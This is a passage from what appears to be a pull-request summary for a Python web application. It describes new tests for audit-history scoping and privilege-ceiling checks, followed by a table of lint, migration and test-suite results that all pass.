  with the correct `target_user_id` (USR-1).
- `tests/test_member_audit_history_scoping.py` — asserts the two new
  allowlist entries are present (USR-3), and a DB-backed test proving a
  manager's own audit-history no longer includes an event they performed on
  a different member, while still including a genuine self-action
  (USR-2) — verified to fail without the fix.
- `tests/test_database_schema.py::test_user_roles_junction_has_both_fks`
  (USR-4) — corrected in place to look up the live table name; verified to
  actually run (not skip) and to still pass against the real schema.
- `tests/test_privilege_ceiling_wiring.py` — two source-inspection tests
  asserting `create_member` calls both ceiling functions and
  `update_user_profile` calls the rank ceiling — cheap, and it fails loudly
  if either call is ever silently dropped (the exact shape of the original
  ORU-1/ORU-7d bugs), closing the coverage gap Codex identified in the
  existing helper-level tests.

## Completion gate

| Check                                                                                                                             | Result                                                                              |
| --------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------- |
| `flake8 app/ tests/ alembic/`                                                                                                     | ✅ 0 violations                                                                     |
| `black --check app/ tests/ alembic/`                                                                                              | ✅ clean                                                                            |
| `isort --check-only app/ tests/ alembic/` (8.0.1, CI's pin)                                                                       | ✅ clean                                                                            |
| `validate_migrations.py --strict`                                                                                                 | ✅ 356 revisions, single head                                                       |
| `pytest tests/test_pii_exposure.py`                                                                                               | ✅ 37 passed (full file — corrected from a `-k` selector that matched only 2 of 37) |
| `pytest tests/ -k "user or organization or member_status or member_leave or rank_grant or role_edit or audit_history or ceiling"` | ✅ 320 passed, 1 skipped (unrelated `py_vapid` optional dep)                        |
| `tsc --noEmit`                                                                                                                    | ✅ 0 errors (no frontend file changed)                                              |
| `eslint .`                                                                                                                        | ✅ 0 errors/warnings (no frontend file changed)                                     |
